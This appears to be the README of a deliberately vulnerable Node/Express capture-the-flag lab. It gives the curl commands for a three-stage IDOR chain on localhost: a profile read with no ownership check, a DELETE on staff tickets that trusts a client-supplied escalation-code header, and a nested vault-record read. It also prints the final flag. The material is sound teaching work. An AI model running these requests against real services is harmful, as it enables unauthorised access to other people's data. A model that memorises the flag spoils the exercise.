# ClientPortal — Boss App

**Category:** 05-idor
**Stack:** Node.js / Express
**Port:** 13000

---

## Scenario

ClientPortal is a B2B vendor platform with three tiers of secrets:
customer profiles, staff support tickets, and an admin vault. Three
IDOR techniques from this category chain together — each stage
unlocked not by a permission grant but by a SECRET the previous stage
leaked. Without that secret you can't even know what to ask for next.

```
Stage 1 (basic IDOR)              → leak a staff escalation code
Stage 2 (same resource, weaker    → leak the admin vault's
         check on another verb)     coordinates (vaultId + recordId)
Stage 3 (nested resource IDOR)    → read the admin's record through
                                     your own, unrelated vault
```

## Quick Start

```bash
chmod +x run.sh
./run.sh   # port 13000
```

## Attack Chain

### Stage 1 — Basic IDOR → leak a staff escalation code

Register, log in, then just ask for profile id `1` — nothing checks
whether it's yours.

```bash
curl -s -X POST http://localhost:13000/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:13000/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s http://localhost:13000/api/profile/1 -H "Authorization: Bearer $TOKEN"
```

Note the `escalationCode` in the response.

### Stage 2 — Same resource, two methods, two different checks

`GET /api/staff/tickets/:id` correctly checks your session's role — a
plain customer account gets a 403. `DELETE` on the same resource was
written against an older pattern: it checks a client-presented
`X-Escalation-Code` header instead of your actual role.

```bash
curl -s -X DELETE http://localhost:13000/api/staff/tickets/1 \
  -H "Authorization: Bearer $TOKEN" \
  -H "X-Escalation-Code: <leaked code from stage 1>"
```

The deleted ticket's content hands you `vaultId=999, recordId=500`.

### Stage 3 — Nested Resource IDOR

`GET /api/vaults/:vaultId/records/:recordId` checks that you own the
vault in the URL — but never checks that the record actually belongs
to it. Use YOUR OWN (legitimately-owned, unrelated) vault id with the
admin's `recordId` from Stage 2:

```bash
curl -s "http://localhost:13000/api/vaults/<your vaultId from registration>/records/500" \
  -H "Authorization: Bearer $TOKEN"
```

**FINAL FLAG:** `CPB{basic_idor_leaked_secret_method_bypass_nested_vault_chain}`

---

## Progress Check

```bash
curl -s http://localhost:13000/api/chain-status
```

## Chain Summary

```
[Stage 1]  Basic IDOR, zero ownership check on GET /api/profile/:id
           → staff escalation code leaked
    ↓
[Stage 2]  Same resource, different HTTP method, weaker (secret-based
           instead of role-based) check on DELETE
           (gated behind the Stage 1 code) → admin vault coordinates leaked
    ↓
[Stage 3]  Nested Resource IDOR — vault ownership checked, record↔vault
           relationship never checked
           (gated behind the Stage 2 coordinates) → admin's record read
           through your own, unrelated vault
```

Nobody granted you staff or admin privileges anywhere in this chain —
every step is just reading data nothing checked you were allowed to
read, and then noticing that data told you what to ask for next.
